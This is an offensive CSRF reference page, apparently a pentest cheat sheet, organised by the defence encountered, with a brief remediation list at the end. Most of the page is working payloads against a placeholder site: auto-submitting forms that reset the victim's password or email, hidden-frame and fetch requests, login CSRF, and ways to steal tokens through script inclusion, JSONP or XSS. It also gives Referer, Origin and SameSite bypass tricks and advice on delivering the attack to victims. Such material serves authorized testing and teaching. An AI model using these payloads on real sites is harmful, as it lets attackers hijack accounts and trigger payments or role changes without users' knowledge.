---
title: Cross-site request forgery — Reference
brand: CS<span>RF</span>
tagline: CSRF reference · by defence
sub: Find what tells a real request from a forged one, then what it forgot
---
A practical reference for finding and exploiting **cross-site request forgery**: making somebody
else's browser send a request to a site where they are signed in. It is organised by the defence
you meet. Use only on systems you are authorized to test. `TARGET` is the vulnerable site and
`ATTACKER` a server you control.

# Workflow

```
1. Pick a request that changes something: password, email, payment, role, settings.
2. Is the session in a cookie? (A token in an Authorization header is not sent by itself.)
3. Does the cookie cross sites?  Read SameSite in the Set-Cookie header (next table).
4. What else in the request could an outsider not know?  token, current password, Referer check...
5. Replay the request without each of those. Whatever survives is your forged request.
6. Build the page, open it in a browser where you are signed in, check that the change happened.
```

> A forged request is blind: the attacker's page cannot read the answer. Pick actions whose
> effect you can see or use afterwards.

# Does the cookie cross? {#does-the-cookie-cross}

| Set-Cookie says | Sent from another site with... |
|---|---|
| `SameSite=None; Secure` | everything: forms, links, images, frames, fetch |
| nothing (Chrome treats it as Lax) | links and redirects (GET, top level). Chrome also sends it with a top-level POST during the first two minutes of the cookie's life |
| `SameSite=Lax` | links and redirects only: top-level GET |
| `SameSite=Strict` | nothing that starts on another site |

Two sites are the same site when scheme and registrable domain match: `app.example.com` and
`blog.example.com` are the same site, different origins. Ports do not count. `localhost` and
`127.0.0.1` are different sites.

# Forging the request

## No defence: the form that submits itself {#no-defence}

```
<form id="f" method="post" action="https://TARGET/account/password">
  <input type="hidden" name="password" value="chosen-by-me">
</form>
<script>document.getElementById('f').submit()</script>
```

Quieter, when the cookie is `SameSite=None`: the victim never leaves your page.

```
<iframe name="quiet" style="display:none"></iframe>
<form id="f" method="post" action="https://TARGET/account/password" target="quiet">...</form>

<script>
fetch('https://TARGET/account/password', {method: 'POST', credentials: 'include', mode: 'no-cors',
      headers: {'Content-Type': 'application/x-www-form-urlencoded'}, body: 'password=chosen-by-me'});
</script>
```

## GET: a link is enough {#get}

If a GET changes state, anything that loads a URL forges it. Top-level navigation works even
with Lax cookies.

```
<script>location = 'https://TARGET/contacts/add?user=me'</script>
<meta http-equiv="refresh" content="0;url=https://TARGET/contacts/add?user=me">
<a href="https://TARGET/contacts/add?user=me">Free pizza</a>

# Needs SameSite=None (the request is not a navigation):
<img src="https://TARGET/contacts/add?user=me">
```

Always test whether a POST endpoint also answers to GET, or to a method override:

```
GET /account/email?email=me@attacker.example
GET /account/email?_method=POST&email=me@attacker.example
POST with header X-HTTP-Method-Override: PUT     (not possible from a form)
```

## A JSON API {#json}

A form cannot send `Content-Type: application/json`, and `fetch` with that header triggers a
preflight that the server has to allow. So test whether the endpoint cares about the header.

```
# text/plain form: the body is name=value, written exactly as given
<form method="post" enctype="text/plain" action="https://TARGET/api/contacts">
  <input type="hidden" name='{"user":"me","pad":"' value='"}'>
</form>
# body sent:  {"user":"me","pad":"="}

# The API also takes form-encoded data? Then it is the plain case again.
user=me
```

> If the server insists on `application/json`, plain CSRF is over. Look for a CORS
> misconfiguration that lets your origin send the header.

## Sign them in to your account {#login-csrf}

The login form is a form too. Forged, it leaves the victim inside **your** account without
noticing, and whatever they save there is yours to read: a card, an address, a search history.

```
<form id="f" method="post" action="https://TARGET/login">
  <input type="hidden" name="username" value="my-account">
  <input type="hidden" name="password" value="my-password">
</form>
<script>document.getElementById('f').submit()</script>
```

No cookie has to cross for this one, so SameSite does not help.

# Getting past defences

## Token flaws {#token-flaws}

One probe per row. Use two accounts of your own.

| Try | If the request still works |
|---|---|
| Remove the token parameter | The token is only checked when present |
| Send an empty token, or any value of the right length | The token is not checked at all |
| Send the token of your other account | The token is not tied to the session |
| Send a token you used an hour ago, or after signing out | Tokens never expire: one leak lasts for ever |
| Change POST to GET | The check only runs on POST |
| Compare tokens across sessions | Static or predictable (hash of the user name, a timestamp) |
| The token is also in a cookie and the two are compared | Double submit: enough if you can set a cookie for the site |

```
<!-- not tied to the session: put in a token from your own account -->
<form id="f" method="post" action="https://TARGET/house/1/requests/7/approve">
  <input type="hidden" name="csrf" value="A-TOKEN-ISSUED-TO-ME">
</form>
```

## The token is good: read it {#steal-the-token}

A correct token has to reach the page somehow. Look for a way to get it out.

```
# It is set by a script file: include the file, read the variable (cross-site script inclusion)
<script src="https://TARGET/account/session.js"></script>
<script>
  f.csrf.value = window.APP.csrf;      // whatever the file defines
  f.submit();
</script>

# It is in a JSONP answer:           <script src="https://TARGET/api/me?callback=grab"></script>
# CORS lets your origin read pages:  fetch(url, {credentials:'include'}) and parse the form
# XSS anywhere on the site:          fetch the form, take the token, post it. Tokens do not stop XSS.
# It travels in a URL:               look for it in Referer headers sent to other sites
```

## Referer and Origin {#referer}

Find the rule by sending the request yourself with different headers.

| The server... | Bypass |
|---|---|
| accepts a request with no Referer | `<meta name="referrer" content="no-referrer">` on your page |
| wants the Referer to contain its host | Put the host in your own URL: `https://ATTACKER/x?TARGET` |
| wants it to start with its host | A host of yours that starts the same: `https://TARGET.attacker.example/` |
| wants it to end with its host | `https://attacker.example/TARGET` or a domain like `notTARGET` |
| checks Origin, but not when it is `null` | Post from a sandboxed frame: `<iframe sandbox="allow-scripts allow-forms" srcdoc="...">` |

```
<!-- Browsers send only the origin to other sites. Ask for the full URL with a response header: -->
Referrer-Policy: unsafe-url

<script>
  history.pushState('', '', '/?TARGET');      // now this page's address contains the host
  document.getElementById('f').submit();
</script>
```

## SameSite {#samesite}

```
# Lax: the cookie travels with a top-level GET. Find a GET that does the job.
<script>location = 'https://TARGET/pay/send?to=me&amount=10'</script>
<script>location = 'https://TARGET/pay/send?_method=POST&to=me&amount=10'</script>

# Lax by default (no attribute) in Chrome: a top-level POST works while the cookie is under two
# minutes old. Force a fresh one first if the site has a way to renew the session (SSO bounce).

# Strict: the request must start on the site itself. Look for a page there that sends its
# visitor on with a script or a meta refresh, to an address you choose:
<script>location = 'https://TARGET/done?back=' + encodeURIComponent('/admin/role?user=me&role=admin')</script>

# Same site, other origin: a subdomain you control or can script (XSS, takeover) is "the site".
```

> A redirect made by the server (302) does not count: the browser remembers that the chain began
> elsewhere and still leaves Strict cookies out. A redirect made by a script on the page starts a
> new request from the site itself.

# Delivery

```
- A link in a message or an email, shortened if needed.
- Stored HTML on the target itself: a comment with an image tag is enough for GET.
- A page the victim already visits: ad, forum signature, compromised site.
- Hidden frames and zero-size forms keep the victim on your page while the request runs.
```

# Remediation

- A token per session (or per request), unpredictable, tied to that session, checked on every
  state-changing request, and refused when missing. Frameworks do this: use theirs.
- Never change state with GET. Do not honour method overrides from the query string.
- `SameSite=Lax` at least for session cookies, `Strict` where it does not hurt. It is a second
  layer: same-site subdomains and on-site redirects get around it.
- Check `Origin` (and `Sec-Fetch-Site`) on unsafe methods, and reject when it is absent or wrong.
- APIs: require `Content-Type: application/json` and do not accept form encodings.
- Ask for the current password, or a second factor, before changing credentials or paying.
- Protect the login form too.
- Do not hand tokens out through script files or JSONP.
